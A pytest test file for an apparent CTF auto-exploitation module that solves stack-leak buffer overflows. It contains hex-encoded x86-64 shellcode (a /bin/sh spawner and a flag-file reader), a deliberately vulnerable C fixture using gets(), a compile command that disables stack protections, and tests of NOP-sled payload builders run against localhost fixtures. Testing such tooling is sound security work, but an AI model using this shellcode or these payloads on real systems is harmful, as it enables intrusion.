from __future__ import annotations

import base64
import json
import socket
import subprocess
import threading

import pytest

from triage_web.autopwn import runner
from triage_web.autopwn import strat_stack_leak as sl

_CAT_FLAG_SC = bytes.fromhex("6a01fe0c2448b8666c61672e747874506a02584889e731f60f0541baffffff7f4889c66a28586a015f990f05")
_SH_SC = bytes.fromhex("31f648bb2f62696e2f2f73685653545f6a3b5831d20f05")

FIXTURE_C = """
#include <stdio.h>
#include <stdlib.h>

void roll(int size) {
    char buf[size];
    printf("LEAK %lu\\n", (unsigned long)&buf);
    do {
        puts("more? (s/n)");
        gets(buf);
        if (buf[0] == 'n') {
            exit(0);
        }
    } while (buf[0] != 's');
}

int main(void) {
    setvbuf(stdin, NULL, _IOLBF, 0);
    setvbuf(stdout, NULL, _IOLBF, 0);
    setvbuf(stderr, NULL, _IOLBF, 0);
    srand(3);
    puts("stack-leak fixture ready");
    do {
        roll((rand() % 125) * 8);
    } while (1);
}
"""


def test_extract_leak_decimal():
    assert sl.extract_leak("Ecco il numero casuale: 140731660560512\n") == 140731660560512


def test_extract_leak_hex():
    assert sl.extract_leak("buf @ 0x7ffd12abc000 ready\n") == 0x7FFD12ABC000


def test_extract_leak_rejects_nonstack_values():
    assert sl.extract_leak("n = 42\ntotal 12345\naddr 0xdeadbeef\n") is None


def test_extract_leak_last_match_wins():
    text = "first 140737488343000 then 140735123456789\n"
    assert sl.extract_leak(text) == 140735123456789


def test_glibc_rand_matches_real_libc():
    assert sl._glibc_rand_seq(1, 5) == [1804289383, 846930886, 1681692777, 1714636915, 1957747793]


def test_predicted_sizes_real_seed3():
    assert sl.predicted_sizes(3)[0] == 968


def test_predicted_sizes_mocked_rand_seq(monkeypatch):
    calls = []

    def fake(seed, count):
        calls.append((seed, count))
        return [seed * 10 + count + i for i in range(count)]

    monkeypatch.setattr(sl, "_glibc_rand_seq", fake)
    sizes = sl.predicted_sizes(100, draws=2, modulo=125, scale=8, deltas=(0, 2))
    assert sizes == {0: (1003 % 125) * 8, 2: (1023 % 125) * 8}
    assert calls == [(100, 2), (102, 2)]


def test_build_payload_layout():
    leak = 0x7FFD00001000
    slot = 1040
    payload = sl.build_payload(leak, slot, _SH_SC)
    assert len(payload) == slot + 8
    assert payload[: slot - len(_SH_SC)] == b"\x90" * (slot - len(_SH_SC))
    assert payload[slot - len(_SH_SC) : slot] == _SH_SC
    assert payload[slot:] == (leak + 0x10).to_bytes(8, "little")


def test_build_payload_rejects_short_slot():
    with pytest.raises(ValueError):
        sl.build_payload(0x7FFD00001000, len(_SH_SC) + 4, _SH_SC)


def test_build_payload_rejects_newline_pointer():
    with pytest.raises(ValueError):
        sl.build_payload(0x7FFF000000FA, 64, _SH_SC)


def test_build_payload_rejects_newline_shellcode():
    with pytest.raises(ValueError):
        sl.build_payload(0x7FFD00001000, 64, b"\x90\x0a\x31")


def test_build_universal_layout():
    leak = 0x7FFC00002000
    sc44 = _CAT_FLAG_SC
    payload = sl.build_universal_payload(leak, sc44)
    assert len(payload) == 0x430
    assert payload[:0x20] == b"\x90" * 0x20
    assert payload[0x20 : 0x20 + len(sc44)] == sc44
    assert payload[0x20 + len(sc44) : 0x50] == b"\x90" * (0x50 - 0x20 - len(sc44))
    ptr = (leak + 0x10).to_bytes(8, "little")
    for off in range(0x50, 0x430, 8):
        assert payload[off : off + 8] == ptr


def test_build_universal_small_shellcode_head_still_64():
    payload = sl.build_universal_payload(0x7FFC00002000, _SH_SC)
    assert len(payload) == 0x430
    assert payload[:0x20] == b"\x90" * 0x20
    assert payload[0x20 : 0x20 + len(_SH_SC)] == _SH_SC
    assert payload[0x20 + len(_SH_SC) : 0x40] == b"\x90" * (0x40 - 0x20 - len(_SH_SC))


def test_build_universal_rejects_newline_pointer():
    with pytest.raises(ValueError):
        sl.build_universal_payload(0x7FFF000000FA, _SH_SC)


def test_parse_driver_output():
    blob = {"transcript": base64.b64encode(b"flag{x}").decode(), "io_log": ["a"], "stopped": "flag"}
    line = sl._DRIVER_MARKER + json.dumps(blob)
    parsed = sl._parse_driver_output(f"noise before\n{line}\nnoise after\n")
    assert parsed == blob
    assert sl._parse_driver_output("nothing here") is None


class _FakeLeakService:
    def __init__(self, leak: int):
        self.leak = leak
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.port: int = self.sock.getsockname()[1]
        self.sock.listen(4)
        self.running = True

    def serve(self) -> None:
        self.sock.settimeout(0.5)
        while self.running:
            try:
                conn, _ = self.sock.accept()
            except TimeoutError:
                continue
            except OSError:
                return
            thread = threading.Thread(target=self._handle, args=(conn,), daemon=True)
            thread.start()

    def _handle(self, conn: socket.socket) -> None:
        try:
            conn.settimeout(5.0)
            conn.sendall(f"LEAK {self.leak}\nmore? ".encode())
            data = conn.recv(65536)
            if b"s\n" not in data:
                try:
                    conn.recv(65536)
                except TimeoutError:
                    pass
            conn.sendall(b"flag{remote_fake_ok}\n")
        except OSError:
            pass
        finally:
            conn.close()

    def close(self) -> None:
        self.running = False
        self.sock.close()


@pytest.fixture()
def fake_leak_service():
    svc = _FakeLeakService(0x7FFD12340000)
    thread = threading.Thread(target=svc.serve, daemon=True)
    thread.start()
    yield svc
    svc.close()
    thread.join(timeout=3)


def test_solve_remote_fake_service(fake_leak_service):
    res = sl.solve_stack_leak(
        "Z:/definitely/missing/target",
        host="127.0.0.1",
        port=fake_leak_service.port,
        seed=3,
        timeout=30.0,
    )
    assert res.ok, res.reason
    assert res.flag == "flag{remote_fake_ok}"
    assert any("LEAK" in line for line in res.io_log)


def test_solve_local_missing_binary_fails(tmp_path):
    res = sl.solve_stack_leak(str(tmp_path / "nope"), timeout=3.0)
    assert res.ok is False
    assert res.reason


def test_solve_local_non_elf_fails(tmp_path):
    target = tmp_path / "plain.txt"
    target.write_text("hello", encoding="utf-8")
    res = sl.solve_stack_leak(str(target), timeout=3.0)
    assert res.ok is False


def _gcc_available() -> bool:
    try:
        probe = subprocess.run(["gcc", "--version"], capture_output=True, timeout=60, check=False)
    except (OSError, subprocess.SubprocessError):
        return False
    return probe.returncode == 0


requires_gcc = pytest.mark.skipif(not _gcc_available(), reason="gcc unavailable")


def _compile_fixture(tmp_path) -> str:
    src = tmp_path / "stackleak_fixture.c"
    src.write_text(FIXTURE_C, encoding="utf-8")
    elf = tmp_path / "stackleak_fixture"
    proc = subprocess.run(
        ["gcc", "-O0", "-fno-stack-protector", "-z", "execstack", "-no-pie", "-o", str(elf), str(src)],
        capture_output=True,
        timeout=120,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr.decode("utf-8", "replace")
    return str(elf)


@requires_gcc
def test_static_recon_fixture(tmp_path):
    elf = _compile_fixture(tmp_path)
    recon = sl.static_recon(elf)
    assert recon["exec_stack"] is True
    assert recon["gnu_stack_flags"]
    assert "gets" in recon["bof_sinks"]
    assert recon["leak_format_strings"]
    assert recon["leak_likely"] is True


@requires_gcc
def test_solve_local_predicted_exact(tmp_path):
    elf = _compile_fixture(tmp_path)
    flag = "flag{stack_leak_fixture_ok}"
    (tmp_path / "flag.txt").write_text(flag, encoding="utf-8")
    res = sl.solve_stack_leak(elf, shellcode=_CAT_FLAG_SC, seed=3, retaddr_pad=0x48, timeout=60.0)
    assert res.ok, res.reason
    assert res.flag == flag


@requires_gcc
def test_solve_local_universal_fallback_shell(tmp_path):
    elf = _compile_fixture(tmp_path)
    flag = "flag{universal_fallback_ok}"
    (tmp_path / "flag.txt").write_text(flag + "\n", encoding="utf-8")
    res = sl.solve_stack_leak(elf, seed=3, retaddr_pad=0x38, timeout=90.0)
    assert res.ok, res.reason
    assert res.flag == flag
    assert any("universal_fallback_ok" in line for line in res.io_log)


@requires_gcc
def test_solve_remote_socat_fixture(tmp_path):
    elf = _compile_fixture(tmp_path)
    flag_value = "flag{socat_stack_leak_ok}"
    (tmp_path / "flag.txt").write_text(flag_value, encoding="utf-8")
    port = runner.pick_port()
    args = {
        "marker": sl._DRIVER_MARKER,
        "host": "127.0.0.1",
        "port": port,
        "shellcode_hex": _CAT_FLAG_SC.hex(),
        "followup_hex": b"s\n".hex(),
        "probe_hex": sl._SHELL_PROBE.hex(),
        "size_hints": [sl.predicted_sizes(3)[d] for d in sl._DELTAS],
        "retaddr_pad": 0x48,
        "universal_rounds": 2,
        "timeout": 45.0,
    }
    server_cmd = runner.build_server_cmd(elf, flag_value, port, workdir=str(tmp_path))
    res = runner.run_script(
        sl._remote_driver_src(),
        net=True,
        server_cmd=server_cmd,
        server_port=port,
        timeout=75.0,
        env={"TRIAGE_STACKLEAK": json.dumps(args)},
    )
    blob = sl._parse_driver_output(res.text)
    assert blob is not None, res.text[-2000:]
    data = base64.b64decode(blob["transcript"])
    flags = runner.extract_flags(data)
    assert flags and flags[0] == flag_value, blob["io_log"][-20:]
